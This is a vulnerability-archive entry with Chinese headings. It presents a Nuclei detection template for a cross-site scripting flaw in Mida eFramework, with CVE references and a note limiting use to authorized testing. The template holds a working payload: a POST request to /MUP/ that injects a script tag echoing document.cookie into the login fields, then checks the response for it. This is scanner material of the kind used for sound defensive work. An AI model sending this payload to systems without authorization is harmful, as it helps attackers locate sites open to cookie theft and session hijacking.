---
title: 'mida-eframework-xss: Mida eFramework - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: midasolutions
product: Mida eFramework
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mida-eframework-xss.yaml
biupoc_url: https://poc.biu.life/ti/XLT1nXDPhjDY5_Hm3jZQo2lRyXLafhuGIPwVGSEbiYV7FOBDokKdywwyTQO1P_sAu6Rcp48-ySp_x4Ki2doZsZIeY1tsYlr9Tbln
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mida-eframework-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2020-15918
- https://nvd.nist.gov/vuln/detail/CVE-2020-15919
- http://elbae.github.io/jekyll/update/2020/07/14/vulns-01.html
- https://scanrepeat.com/vulnerability-database/eframework-cross-site-scripting
- https://www.cve.org/CVERecord?id=CVE-2020-15919
- https://github.com/trickest/cve/blob/main/2020/CVE-2020-15919.md
---

# mida-eframework-xss: Mida eFramework - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XLT1nXDPhjDY5_Hm3jZQo2lRyXLafhuGIPwVGSEbiYV7FOBDokKdywwyTQO1P_sAu6Rcp48-ySp_x4Ki2doZsZIeY1tsYlr9Tbln) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Mida eFramework
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Mida eFramework contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: mida-eframework-xss

info:
  name: Mida eFramework - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: Mida eFramework contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/48768
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: mida,xss,edb,vuln

http:
  - raw:
      - |
        POST /MUP/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{Hostname}}/MUP

        UPusername=%22%3E%3Cscript%3Ejavascript%3Aalert%28document.cookie%29%3C%2Fscript%3E&UPpassword=%22%3E%3Cscript%3Ejavascript%3Aalert%28document.cookie%29%3C%2Fscript%3E

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '"><script>javascript:alert(document.cookie)</script>'
# digest: 4a0a00473045022036c6434ac9ff49b7c76afee9ec005c2c98a42a2fe94fc6ddff4e501d418d7ccf022100e4a58059930ec8e688466164d7f92da306a75a56eed30dda886bd229b14e07a9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mida-eframework-xss-mida-eframework-cross-site-scripting.yaml`](../../pocs/2025/2025_mida-eframework-xss-mida-eframework-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mida-eframework-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2020-15918
- https://nvd.nist.gov/vuln/detail/CVE-2020-15919
- http://elbae.github.io/jekyll/update/2020/07/14/vulns-01.html
- https://scanrepeat.com/vulnerability-database/eframework-cross-site-scripting
- https://www.cve.org/CVERecord?id=CVE-2020-15919
- https://github.com/trickest/cve/blob/main/2020/CVE-2020-15919.md
